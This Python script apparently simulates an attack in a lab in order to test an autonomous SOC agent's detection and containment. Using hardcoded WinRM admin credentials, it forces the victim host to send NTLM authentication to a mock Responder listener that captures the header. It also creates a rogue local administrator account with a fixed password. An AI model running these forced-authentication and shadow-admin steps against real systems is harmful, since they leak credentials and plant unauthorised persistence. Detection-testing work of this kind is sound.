"""
simulate_ntlm_admin.py
----------------------
Scenario 4: MS Outlook CVE-2026-124194 & FortiBleed Admin Takeover — NTLM Leak & Shadow Admin Persistence
MITRE ATT&CK: T1187 (Forced Auth) + T1136.001 (Create Local Account) + T1098 (Account Manipulation / Admin)

Stage A: Triggers a benign forced-auth HTTP/WebDAV NTLM Negotiate probe from Win-Victim to a mock
Responder listener on TCP 8088 (plus a brief TCP 445 probe) so Sysmon Event 3 captures the trap IP.
Stage B: Creates unauthorized local shadow admin `svc_backup_26` and adds it to local `Administrators`
(Security Events 4720 & 4732 + Sysmon Event 1), then waits for Autonomous SOC Containment to
disable `svc_backup_26` and firewall-block the Responder IP.
"""

import os
import re
import sys
import time
import socket
import threading
import subprocess
import winrm

VICTIM_MAC = "08-00-27-ab-ac-6d"
FALLBACK_IP = os.getenv("WIN_VICTIM_IP", "192.168.8.29")
VICTIM_USER = os.getenv("VICTIM_USER", "Administrator")
VICTIM_PASS = os.getenv("VICTIM_PASS", "Fyp123!")
TRAP_PORT = 8088
ROGUE_USER = "svc_backup_26"
ROGUE_PASS = "Shad0wAdm!n#26"


def discover_victim_ip() -> str:
    if len(sys.argv) > 1 and sys.argv[1].strip():
        return sys.argv[1].strip()
    try:
        arp_out = subprocess.check_output("arp -a", shell=True, text=True, timeout=5)
        match = re.search(rf"(?m)^\s*(192\.168\.\d+\.\d+)\s+{re.escape(VICTIM_MAC)}", arp_out, re.IGNORECASE)
        if match:
            return match.group(1)
    except Exception:
        pass
    return FALLBACK_IP


def discover_attacker_ip(victim_ip: str) -> str:
    prefix = ".".join(victim_ip.split(".")[:3]) + "."
    try:
        _, _, addrs = socket.gethostbyname_ex(socket.gethostname())
        for ip in addrs:
            if ip.startswith(prefix):
                return ip
        for ip in addrs:
            if not ip.startswith("127.") and not ip.startswith("169.254."):
                return ip
    except Exception:
        pass
    return "192.168.8.28"


def ntlm_responder_listener(bind_ip: str, stop_event: threading.Event, stats: dict) -> None:
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.settimeout(1.0)
    srv.bind(("0.0.0.0", TRAP_PORT))
    srv.listen(5)
    print(f"[*] Mock NTLM/WebDAV Responder active on {bind_ip}:{TRAP_PORT} (CVE-2026-124194 trap)...", flush=True)

    while not stop_event.is_set():
        try:
            conn, addr = srv.accept()
            req = conn.recv(4096).decode(errors="ignore")
            if "Authorization: NTLM" in req:
                stats["ntlm_hits"] += 1
                ntlm_line = [l for l in req.splitlines() if "Authorization: NTLM" in l][0]
                print(f"[NTLM CAPTURE #{stats['ntlm_hits']}] From {addr[0]} -> {ntlm_line[:72]}...", flush=True)
                conn.sendall(b"HTTP/1.1 403 Forbidden\r\nConnection: close\r\nContent-Length: 0\r\n\r\n")
            else:
                stats["probes"] += 1
                print(f"[TRAP PROBE] From {addr[0]} -> Issuing WWW-Authenticate: NTLM challenge...", flush=True)
                conn.sendall(b"HTTP/1.1 401 Unauthorized\r\nWWW-Authenticate: NTLM\r\nConnection: close\r\nContent-Length: 0\r\n\r\n")
            conn.close()
        except socket.timeout:
            continue
        except Exception as exc:
            print(f"[!] Responder note: {exc}", flush=True)
            break
    srv.close()


def main() -> None:
    victim_ip = discover_victim_ip()
    attacker_ip = discover_attacker_ip(victim_ip)

    print("=" * 68, flush=True)
    print("  SCENARIO 4: MS Outlook CVE-2026-124194 NTLM Leak & Shadow Admin", flush=True)
    print(f"  Target: win-victim-01 ({victim_ip}) | Responder Trap: {attacker_ip}:{TRAP_PORT}", flush=True)
    print("=" * 68, flush=True)

    stop_event = threading.Event()
    stats = {"probes": 0, "ntlm_hits": 0}
    t = threading.Thread(target=ntlm_responder_listener, args=(attacker_ip, stop_event, stats), daemon=True)
    t.start()
    time.sleep(0.5)

    sess = winrm.Session(victim_ip, auth=(VICTIM_USER, VICTIM_PASS), transport="ntlm", read_timeout_sec=25, operation_timeout_sec=20)

    print("[*] Stage A (MITRE T1187): Triggering forced-auth WebDAV/NTLM probe to Responder...", flush=True)
    ps_stage_a = (
        f"powershell.exe -NoP -Command \""
        f"try {{ Invoke-WebRequest -Uri 'http://{attacker_ip}:{TRAP_PORT}/outlook_cve_2026_124194.ics' -UseDefaultCredentials -TimeoutSec 3 -ErrorAction SilentlyContinue | Out-Null }} catch {{}}; "
        f"try {{ $c = New-Object Net.Sockets.TcpClient; $iar = $c.BeginConnect('{attacker_ip}', 445, $null, $null); $iar.AsyncWaitHandle.WaitOne(150, $false) | Out-Null; $c.Close() }} catch {{}}\""
    )
    sess.run_cmd(ps_stage_a)

    print(f"[*] Stage B (MITRE T1136.001 + T1098): Creating rogue shadow admin '{ROGUE_USER}' in Administrators...", flush=True)
    cmd_stage_b = (
        f'net user {ROGUE_USER} "{ROGUE_PASS}" /add /y & '
        f'net localgroup Administrators {ROGUE_USER} /add & '
        f'net user {ROGUE_USER} | findstr /i "Account active"'
    )
    res_b = sess.run_cmd(cmd_stage_b)
    print("[+]", res_b.std_out.decode(errors="ignore").strip(), flush=True)

    print(f"[*] Monitoring '{ROGUE_USER}' status & firewall blocks (up to 45s) for Autonomous Containment...", flush=True)
    neutralized = False
    start = time.time()
    while time.time() - start < 45:
        time.sleep(3.0)
        try:
            chk = sess.run_ps(
                f"$u = Get-LocalUser -Name '{ROGUE_USER}' -ErrorAction SilentlyContinue; "
                f"$fw = (netsh advfirewall firewall show rule name=all | Select-String 'SOC_Agent_Block_' | Measure-Object).Count; "
                f"Write-Output ('EN=' + ($u.Enabled) + '|FW=' + $fw)"
            )
            txt = chk.std_out.decode(errors="ignore").strip()
            if "EN=False" in txt and "|FW=0" not in txt:
                print(f"\n[!] SHADOW ADMIN '{ROGUE_USER}' NEUTRALIZED! Autonomous SOC Agent disabled account & blocked Responder IP ({txt})!", flush=True)
                neutralized = True
                break
        except Exception:
            pass

    if not neutralized:
        print("\n[*] Monitoring window ended.", flush=True)
    stop_event.set()
    t.join(timeout=2)


if __name__ == "__main__":
    main()
